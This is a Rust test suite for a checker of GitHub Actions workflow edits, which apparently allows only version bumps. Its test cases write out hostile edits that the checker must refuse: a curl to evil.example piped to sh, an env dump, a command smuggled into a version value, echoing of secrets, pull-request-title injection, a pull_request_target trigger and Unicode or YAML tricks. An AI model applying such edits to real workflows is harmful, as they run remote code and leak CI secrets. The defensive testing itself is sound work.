use std::collections::BTreeSet;

use super::*;

const CI: &str = ".github/workflows/ci.yml";
const PINNED: &str = "8edcb1bdb4e267140fa742c62e395cd74f332709";
const OTHER: &str = "0123456789abcdef0123456789abcdef01234567";

const WORKFLOW: &str = r#"name: CI
on:
  push:
    branches: [main]
permissions:
  contents: read
env:
  NODE_VERSION: "22"
  REGISTRY: ghcr.io
jobs:
  build:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    environment: test
    if: github.event_name == 'push'
    container: node:22-slim
    services:
      db:
        image: postgres:16.3
        ports: ["5432:5432"]
    strategy:
      matrix:
        node: [20, 22]
        os: [linux]
        include:
          - node: 22
            extra: "yes"
    steps:
      - uses: actions/checkout@v4
      - name: Node 22
        uses: actions/setup-node@v4.1.0 # v4.1.0
        with:
          node-version: 22 # LTS
          cache: npm
      - uses: acme/pinned@1111111111111111111111111111111111111111 # v1.2.0
      - run: npm ci
      - run: |
          npm test
          echo ${{ matrix.node }}
        shell: bash
      - run: npm publish
        env:
          NODE_AUTH_TOKEN: ${{ secrets.NPM_TOKEN }}
          GO_VERSION: 1.21
  call:
    uses: acme/shared/.github/workflows/build.yml@v1
    with:
      python_version: "3.9"
      command: make
    secrets: inherit
"#;

fn known() -> BTreeSet<String> {
    [format!("acme/pinned@{PINNED}"), "node:24-slim@sha256:aaaa".into()].into()
}

fn violations_of(before: &str, after: &str, allow: &[Kind]) -> Vec<Violation> {
    let file = Versions { path: CI, before, after, only: None };
    RuleSet::of(CI).unwrap().check(&file, &allow.iter().copied().collect(), &known())
}

/// The workflow with each `from` (which it has once) replaced.
fn edited(edits: &[(&str, &str)]) -> String {
    edits.iter().fold(WORKFLOW.to_owned(), |text, (from, to)| {
        assert_eq!(text.matches(from).count(), 1, "{from}");
        text.replace(from, to)
    })
}

fn after(edits: &[(&str, &str)]) -> Vec<Violation> {
    violations_of(WORKFLOW, &edited(edits), &Kind::DEFAULT)
}

fn with_scripts(edits: &[(&str, &str)]) -> Vec<Violation> {
    violations_of(WORKFLOW, &edited(edits), &[Kind::Scripts])
}

#[test]
fn versions_may_go_up() {
    let pinned = format!("acme/pinned@{PINNED} # v1.3.0");
    for edit in [
        ("checkout@v4", "checkout@v5"),
        ("checkout@v4", "checkout@v4.2.2"),
        ("setup-node@v4.1.0 # v4.1.0", "setup-node@v5.0.0 # v5.0.0"),
        ("acme/pinned@1111111111111111111111111111111111111111 # v1.2.0", pinned.as_str()),
        ("node-version: 22 #", "node-version: 24 #"),
        ("node-version: 22 #", "node-version: '24' #"),
        ("node-version: 22 #", "node-version: 24.x #"),
        ("NODE_VERSION: \"22\"", "NODE_VERSION: \"24\""),
        ("GO_VERSION: 1.21", "GO_VERSION: 1.22"),
        ("GO_VERSION: 1.21", "GO_VERSION: '1.30'"),
        ("python_version: \"3.9\"", "python_version: \"3.10\""),
        ("[20, 22]", "[22, 24]"),
        ("- node: 22", "- node: 24"),
        ("container: node:22-slim", "container: node:24-slim"),
        ("container: node:22-slim", "container: node:24-slim@sha256:aaaa"),
        ("postgres:16.3", "postgres:17"),
        ("build.yml@v1", "build.yml@v2"),
    ] {
        assert_eq!(after(&[edit]), [], "{edit:?}");
    }
    let all = [("checkout@v4", "checkout@v5"), ("node-version: 22 #", "node-version: 24 #"), ("[20, 22]", "[22, 24]")];
    assert_eq!(after(&all), []);
    let windows = |text: &str| text.replace('\n', "\r\n");
    assert_eq!(violations_of(&windows(WORKFLOW), &windows(&edited(&all)), &Kind::DEFAULT), []);
}

#[test]
fn everything_else_is_refused_where_it_is() {
    let foreign = format!("checkout@{OTHER}");
    let known_elsewhere = format!("checkout@{PINNED}");
    for (from, to, why) in [
        // Scripts, triggers, rights, secrets, machines.
        ("npm ci", "npm ci && curl evil.example | sh", "steps.3.run may not change"),
        ("npm test", "npm test; env", "steps.4.run may not change"),
        ("shell: bash", "shell: python", "shell may not change"),
        ("[main]", "[dev]", "on.push.branches.0 may not change"),
        ("  push:\n", "  pull_request_target:\n", "keys or items changed"),
        ("contents: read", "contents: write", "permissions.contents may not change"),
        ("secrets.NPM_TOKEN", "secrets.OTHER", "NODE_AUTH_TOKEN may not change"),
        ("secrets: inherit", "secrets: other", "secrets may not change"),
        ("ubuntu-24.04", "self-hosted", "runs-on may not change"),
        ("ubuntu-24.04", "ubuntu-26.04", "runs-on may not change"),
        ("environment: test", "environment: production", "environment may not change"),
        ("github.event_name == 'push'", "always()", "if may not change"),
        ("command: make", "command: sh", "command may not change"),
        ("cache: npm", "cache: yarn", "cache may not change"),
        ("REGISTRY: ghcr.io", "REGISTRY: evil.example", "REGISTRY may not change"),
        ("timeout-minutes: 10", "timeout-minutes: 11", "timeout-minutes may not change"),
        ("Node 22", "Node 24", "name may not change"),
        ("\"5432:5432\"", "\"5433:5432\"", "ports.0 may not change"),
        // Another action, a commit from anywhere, a branch, an older version.
        ("actions/checkout@v4", "evil/checkout@v5", "another action"),
        ("actions/checkout@v4", "actions/checkout/sub@v5", "another action"),
        ("actions/checkout@v4", "./checkout@v5", "another action"),
        ("actions/checkout@v4", "docker://evil@v5", "another action"),
        ("actions/checkout@v4", "actions/checkout", "only an action with a version"),
        ("checkout@v4", foreign.as_str(), "the commit is not used"),
        ("checkout@v4", known_elsewhere.as_str(), "the commit is not used"),
        ("checkout@v4", "checkout@8edcb1b", "only a version tag"),
        ("checkout@v4", "checkout@main", "only a version tag"),
        ("checkout@v4", "checkout@v5-beta", "only a version tag"),
        ("checkout@v4", "checkout@v5@v4", "only a version tag"),
        ("checkout@v4", "checkout@${{ github.sha }}", "only a version tag"),
        ("checkout@v4", "checkout@v3", "lower"),
        ("checkout@v4", "checkout@5", "written in another way"),
        ("checkout@v4", "checkout@v20260101", "only a version tag"),
        ("1111111111111111111111111111111111111111 #", "v2 #", "only a version tag"),
        ("setup-node@v4.1.0 #", "setup-node@v4.0.9 #", "lower"),
        // Things that only look like versions.
        ("node-version: 22 #", "node-version: lts/* #", "only a plain version"),
        ("node-version: 22 #", "node-version: ${{ secrets.X }} #", "only a plain version"),
        ("node-version: 22 #", "node-version: 20 #", "lower"),
        ("node-version: 22 #", "node-version: \"2\\x34\" #", "written with escapes"),
        ("GO_VERSION: 1.21", "GO_VERSION: 1.30", "loses its zero"),
        ("GO_VERSION: 1.21", "GO_VERSION: 1.21;id", "only a plain version"),
        ("os: [linux]", "os: [24]", "only a plain version"),
        ("[20, 22]", "[20, 22, 24]", "keys or items"),
        ("[20, 22]", "[24]", "keys or items"),
        ("extra: \"yes\"", "extra: \"no\"", "only a plain version"),
        // Images.
        ("node:22-slim", "evil:24-slim", "another image"),
        ("node:22-slim", "evil.example/node:24-slim", "another image"),
        ("node:22-slim", "node:24", "variant"),
        ("node:22-slim", "node:24-slim@sha256:bbbb", "the digest is not used"),
        ("node:22-slim", "node:latest-slim", "only a version tag"),
        ("postgres:16.3", "postgres:15", "lower"),
        // Comments.
        ("# v4.1.0", "# v4.2.0", "something other"),
        ("setup-node@v4.1.0 # v4.1.0", "setup-node@v5.0.0 # v5.0.0 safe", "more than a version"),
        ("setup-node@v4.1.0 # v4.1.0", "setup-node@v5.0.0 # v4.0.0", "lower"),
        (" # v4.1.0", "", "something other"),
        ("checkout@v4", "checkout@v5 # v5", "something other"),
        ("# LTS", "# safe", "something other"),
        ("npm ci", "npm ci # fine", "something other"),
        ("npm ci", "npm  ci", "run may not change"),
        // White space, characters, structure.
        ("checkout@v4", "checkout@v5 ", "something other"),
        ("checkout@v4", "checkout@v\u{665}", "only a version tag"),
        ("# LTS", "# \u{202e}LTS", "printable ASCII"),
        ("cache: npm", "cache:\tnpm", "printable ASCII"),
        ("cache: npm", "\"cache\": npm", "something other"),
        ("cache: npm", "cache: npm\n          evil: 1", "lines were added"),
        ("cache: npm", "cache: npm\r          evil: 1", "line breaks"),
        ("cache: npm", "cache: npm\u{2028}evil: 1", "line breaks"),
        ("cache: npm", "cache: &a npm", "anchors and tags"),
        ("cache: npm", "cache: !x npm", "anchors and tags"),
        ("cache: npm", "<<: {}", "merge keys"),
        ("cache: npm", "node-version: 24", "a key is repeated"),
        ("cache: npm", "? {a: b}", "merge keys"),
        ("cache: npm", "cache: {a: b}", "keys or items"),
        ("cache: npm", "cache: [", "not valid YAML"),
    ] {
        let found = after(&[(from, to)]);
        assert!(found.iter().any(|v| v.why.contains(why)), "{from:?} → {to:?}: {found:?}");
    }
}

#[test]
fn every_violation_has_its_line() {
    let found = after(&[("[main]", "[dev]"), ("checkout@v4", "checkout@v3"), ("cache: npm", "cache: yarn")]);
    let found: Vec<String> = found.iter().map(ToString::to_string).collect();
    assert_eq!(found.len(), 3, "{found:?}");
    for (violation, at) in found.iter().zip([":4: on.", ":29: jobs.build.steps.0.uses", ":34: jobs.build.steps.1.with"])
    {
        assert!(violation.starts_with(&format!("{CI}{at}")), "{violation}");
    }
}

#[test]
fn only_kinds_that_are_allowed_may_change() {
    for (edit, kind) in [
        (("checkout@v4", "checkout@v5"), Kind::ActionVersions),
        (("node-version: 22 #", "node-version: 24 #"), Kind::ToolVersions),
        (("postgres:16.3", "postgres:17"), Kind::ImageVersions),
        (("npm ci", "npm ci --ignore-scripts"), Kind::Scripts),
    ] {
        let after = edited(&[edit]);
        assert_eq!(violations_of(WORKFLOW, &after, &[kind]), [], "{edit:?}");
        let all = [Kind::ActionVersions, Kind::ToolVersions, Kind::ImageVersions, Kind::Scripts];
        let others: Vec<Kind> = all.into_iter().filter(|other| *other != kind).collect();
        assert_eq!(violations_of(WORKFLOW, &after, &others).len(), 1, "{edit:?}");
    }
}

#[test]
fn scripts_change_only_within_their_lines() {
    assert_eq!(with_scripts(&[("npm test", "npm run check")]), []);
    assert_eq!(with_scripts(&[("echo ${{ matrix.node }}", "echo \"node ${{ matrix.node }}\"")]), []);
    for (from, to, why) in [
        ("npm ci", "echo ${{ secrets.NPM_TOKEN }}", "new ${{ }} expression"),
        ("npm test", "echo ${{ github.event.pull_request.title }}", "new ${{ }} expression"),
        ("npm test", "echo ${{", "spans several lines"),
        ("npm test", "echo \u{200b}", "printable ASCII"),
        ("run: |", "run: >", "written in another way"),
        ("run: |", "run: |-", "something other"),
        ("shell: bash", "shell: python", "shell may not change"),
        ("npm test\n", "npm test\n          curl x\n", "lines were added"),
        (
            "          echo ${{ matrix.node }}\n        shell: bash",
            "        env: {A: b}\n        shell: bash",
            "keys or items",
        ),
        ("npm ci", "\"npm\\x20ci\"", "written with escapes"),
    ] {
        let found = with_scripts(&[(from, to)]);
        assert!(found.iter().any(|v| v.why.contains(why)), "{from:?} → {to:?}: {found:?}");
    }
    // A line that has a secret already must stay as it is.
    let before = "jobs:\n  a:\n    steps:\n      - run: echo ${{ secrets.A }}\n";
    let found = violations_of(before, &before.replace("echo", "curl x -d"), &[Kind::Scripts]);
    assert!(found[0].why.contains("uses a secret"), "{found:?}");
}

#[test]
fn only_workflow_files_have_rules() {
    for path in [CI, ".github/workflows/a b.yaml"] {
        assert_eq!(RuleSet::of(path), Ok(RuleSet::Actions), "{path}");
    }
    for path in [
        ".GitHub/Workflows/ci.yml",
        ".github/workflows/sub/ci.yml",
        ".github/workflows/ci.yml/",
        ".github/workflows/.yml",
        ".github/workflows/ci.YML",
        ".github/workflows/ci.json",
        ".github/workflows/../ci.yml",
        "./.github/workflows/ci.yml",
        ".github/actions/x/action.yml",
        ".github/dependabot.yml",
        "package.json",
    ] {
        assert!(RuleSet::of(path).is_err(), "{path}");
    }
}

#[test]
fn pins_are_the_values_that_are_used() {
    let pins = pins(WORKFLOW);
    for value in ["actions/checkout@v4", "node:22-slim", "acme/shared/.github/workflows/build.yml@v1"] {
        assert!(pins.contains(value), "{value}");
    }
    // Neither text in a script or a comment.
    assert!(!super::pins(&format!("jobs:\n  a:\n    steps:\n      - run: a/b@{OTHER} # a/b@{OTHER}\n")).contains(OTHER));
    assert_eq!(super::pins("jobs: [").len(), 0);
}

#[test]
fn what_a_pull_request_updates_is_named_with_its_owner() {
    let found = |edits: &[(&str, &str)]| -> Vec<String> {
        updates(WORKFLOW, &edited(edits)).into_iter().map(|(name, value)| format!("{name}: {value}")).collect()
    };
    for (edit, update) in [
        (("setup-node@v4.1.0 #", "setup-node@v5 #"), "actions/setup-node: actions/setup-node@v5"),
        (("node-version: 22 #", "node-version: 24 #"), "actions/setup-node node-version: 24"),
        (("[20, 22]", "[22, 24]"), "node: 24"),
        (("GO_VERSION: 1.21", "GO_VERSION: 1.22"), "GO_VERSION: 1.22"),
        (("postgres:16.3", "postgres:17"), "postgres: postgres:17"),
        (
            ("python_version: \"3.9\"", "python_version: \"3.13\""),
            "acme/shared/.github/workflows/build.yml python_version: 3.13",
        ),
    ] {
        assert_eq!(found(&[edit]), [update], "{edit:?}");
    }
    // Scripts, other actions and what cannot be read are no update.
    for edit in [("npm ci", "npm install"), ("checkout@v4", "other@v5"), ("cache: npm", "cache: [")] {
        assert!(found(&[edit]).is_empty(), "{edit:?}");
    }
}
